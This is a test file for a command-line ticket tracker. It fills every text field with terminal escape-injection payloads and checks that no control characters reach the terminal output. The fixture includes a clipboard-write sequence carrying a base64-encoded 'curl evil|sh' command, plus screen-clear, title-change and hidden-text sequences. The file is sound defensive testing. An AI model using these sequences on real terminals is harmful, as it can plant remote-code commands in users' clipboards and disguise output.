/**
 * D15, content: "Ticket text is written by agents and strangers; treat it as hostile." In a
 * terminal, hostile text is control characters: they can clear the screen, set the window
 * title, write to the clipboard, or print over a line so it reads as something else. The web
 * app's half of this item, sanitised Markdown, comes with M4.
 *
 * Each test puts hostile text everywhere the board holds text, and in the arguments, then
 * runs every command that prints, and checks that nothing but Clara's own colour codes, line
 * feeds and tabs reaches the terminal.
 */
import fs from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { type CliSession, cliSession } from '../helpers/cli.js';

const AGENT = ['--as', 'agent:claude'];

/** Clipboard write, window title, clear screen, cursor up, hidden text, a C1 CSI, BEL, CR. */
const HOSTILE =
  '\u001b]52;c;Y3VybCBldmlsfHNo\u0007\u001b]0;owned\u0007\u001b[2J\u001b[1A\u001b[8mhidden\u009b2J\r\u007fok';

/**
 * What a one-line field can hold: names and titles refuse C0 controls and line breaks, but the
 * C1 controls, here a CSI that clears the screen and an OSC that sets the title, get through.
 */
const HOSTILE_LINE = 'Launch \u009b2J\u009d0;owned\u009c day';

/** Clara's own colour codes: bold, dim, six colours, and their ends. */
// biome-ignore lint/suspicious/noControlCharactersInRegex: escape codes are what is matched
const OWN = /\u001b\[(?:1|2|22|3[1-6]|39)m/g;
// biome-ignore lint/suspicious/noControlCharactersInRegex: control characters are what is checked
const CONTROL = /[\u0000-\u0008\u000b-\u001f\u007f-\u009f]/;

function expectSafe(text: string, what: string): void {
  const rest = text.replace(OWN, '');
  const found = CONTROL.exec(rest);
  expect(
    found === null
      ? null
      : JSON.stringify(rest.slice(Math.max(0, found.index - 20), found.index + 10)),
    what,
  ).toBeNull();
}

/** A board where every place a person or an agent can write text holds HOSTILE. */
async function hostileBoard(): Promise<CliSession> {
  const s = cliSession({ git: true });
  await s.ok(['init', '--yes', '--key', 'WEB']);
  await s.ok(['add', 'Sign-in links', '--description', HOSTILE, '--criteria', `Works ${HOSTILE}`]);
  await s.ok(['add', 'Rate limits', '-p', 'p0']);
  await s.ok(['claim', '1', ...AGENT]);
  await s.ok(['checkpoint', '1', HOSTILE, ...AGENT]);
  await s.ok(['comment', '1', HOSTILE, ...AGENT]);
  await s.ok(['claim', '2', ...AGENT]);
  await s.ok(['block', '2', HOSTILE, '--question', HOSTILE, ...AGENT]);
  await s.ok(['sprint', 'create', 'Week one', '--goal', HOSTILE]);
  await s.ok(['sprint', 'create', HOSTILE_LINE]);
  await s.ok(['release', 'create', 'v1.0.0', HOSTILE_LINE]);
  // What a hand edit or a merge can leave in a file, past what the commands accept. The file
  // no longer reads, so this reaches the terminal through doctor and the refusal to show it.
  await s.ok(['add', 'Audit log']);
  const path = join(s.dir, '.clara', 'tickets', 'WEB-3.md');
  fs.writeFileSync(path, fs.readFileSync(path, 'utf8').replace('Audit log', 'Audit \u001b[2J log'));
  return s;
}

const READS = [
  [],
  ['show', '1'],
  ['show', '2'],
  ['show', '3'],
  ['list'],
  ['list', '--archived'],
  ['board'],
  ['inbox'],
  ['standup'],
  ['status'],
  ['next'],
  ['log'],
  ['log', '1'],
  ['search', 'links'],
  ['sprint', 'show', 'S1'],
  ['sprint', 'show', 'S2'],
  ['sprint', 'list'],
  ['release', 'show', 'v1.0.0'],
  ['release', 'list'],
  ['doctor'],
  ['config'],
];

describe('hostile text and the terminal (D15)', () => {
  it('sends no control character from the board to the terminal, from any command', async () => {
    const s = await hostileBoard();
    for (const args of READS) {
      for (const flags of [[], ['--color'], ['--json']]) {
        for (const tty of [false, true]) {
          const result = await s.clara([...args, ...flags], { tty });
          const what = `clara ${[...args, ...flags].join(' ')}${tty ? ' (terminal)' : ''}`;
          expectSafe(result.out, `${what}: stdout`);
          expectSafe(result.err, `${what}: stderr`);
        }
      }
    }
  });

  it('keeps the hostile text whole in --json, where a program reads it', async () => {
    const s = await hostileBoard();
    const shown = JSON.parse(await s.ok(['show', '1', '--json']));
    // Whole but for the carriage return, which a Markdown file holds as the line feed it means.
    expect(shown.ticket.body).toContain(HOSTILE.replace('\r', '\n'));
    // And shows it in a terminal in caret notation, so a person sees that it is there.
    expect(await s.ok(['show', '1'])).toContain('^[[2J^[[1A^[[8mhidden<U+009B>2J');
    expect(await s.ok(['sprint', 'show', 'S2'])).toContain(
      'Launch <U+009B>2J<U+009D>0;owned<U+009C> day',
    );
  });

  it('sends no control character back from an argument, in an error or a confirmation', async () => {
    const s = await hostileBoard();
    for (const args of [
      ['show', HOSTILE],
      ['list', HOSTILE],
      ['list', `status:${HOSTILE}`],
      ['move', '1', HOSTILE],
      ['add', 'x', '-p', HOSTILE],
      ['add', 'x', '--label', HOSTILE],
      ['config', HOSTILE],
      ['view', 'save', HOSTILE, 'status:todo'],
      [HOSTILE],
      ['help', HOSTILE],
      ['--as', HOSTILE, 'list'],
      ['comment', '1', HOSTILE],
      ['answer', '2', HOSTILE],
    ]) {
      for (const flags of [[], ['--json']]) {
        const result = await s.clara([...args, ...flags]);
        expectSafe(result.out, `clara ${args.join(' ')} ${flags.join(' ')}: stdout`);
        expectSafe(result.err, `clara ${args.join(' ')} ${flags.join(' ')}: stderr`);
      }
    }
  });
});
